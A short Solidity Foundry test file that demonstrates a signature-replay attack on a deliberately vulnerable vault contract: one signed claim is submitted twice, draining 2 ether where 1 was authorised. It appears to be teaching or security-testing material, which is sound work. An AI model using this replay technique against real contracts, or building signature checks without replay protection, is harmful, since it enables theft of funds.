pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/VulnerableSignatureReplay.sol";

contract VulnerableSignatureReplayTest is Test {
    VulnerableSignatureReplay vault;

    uint256 signerKey = 0xA11CE;
    address signer;
    address recipient = address(0xB0B);

    function setUp() public {
        vm.deal(address(this), 10 ether);

        signer = vm.addr(signerKey);
        vault = new VulnerableSignatureReplay{value: 5 ether}(signer);
    }

    function test_SignatureReplayAttack() public {
        uint256 amount = 1 ether;

        bytes32 message = keccak256(abi.encodePacked(address(vault), recipient, amount));

        bytes32 ethSignedMessage = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", message));

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerKey, ethSignedMessage);

        vault.claim(recipient, amount, v, r, s);
        assertEq(recipient.balance, 1 ether);

        vault.claim(recipient, amount, v, r, s);
        assertEq(recipient.balance, 2 ether);

        assertEq(address(vault).balance, 3 ether);
    }
}
